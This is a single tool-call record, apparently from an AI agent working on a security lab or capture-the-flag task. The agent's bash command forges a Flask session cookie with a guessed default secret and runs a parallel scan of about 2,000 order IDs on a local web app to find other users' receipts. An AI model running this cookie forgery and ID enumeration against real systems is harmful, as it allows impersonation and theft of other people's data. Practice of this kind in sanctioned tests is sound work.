# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"T=$(flask-unsign --sign --cookie '{\"user_id\": 10032}' --secret 'your_secret_key'); seq 200000 200400 \u003e /tmp/ids1; seq 290000 290400 \u003e /tmp/ids2; seq 299000 299400 \u003e /tmp/ids3; seq 301000 301400 \u003e /tmp/ids4; seq 400000 400400 \u003e /tmp/ids5; cat /tmp/ids1 /tmp/ids2 /tmp/ids3 /tmp/ids4 /tmp/ids5 | xargs -P 20 -I{} sh -c 'code=$(curl -s -o /tmp/rr.html -w \"%{http_code}:%{size_download}\" -H \"Cookie: session='$T'\" http://127.0.0.1:32768/order/{}/receipt); [ \"${code%%:*}\" != \"500\" ] \u0026\u0026 echo \"id={} $code\"' | sort; echo done-broad-sweep"},"identifier":"broad_order_sweep"}
```

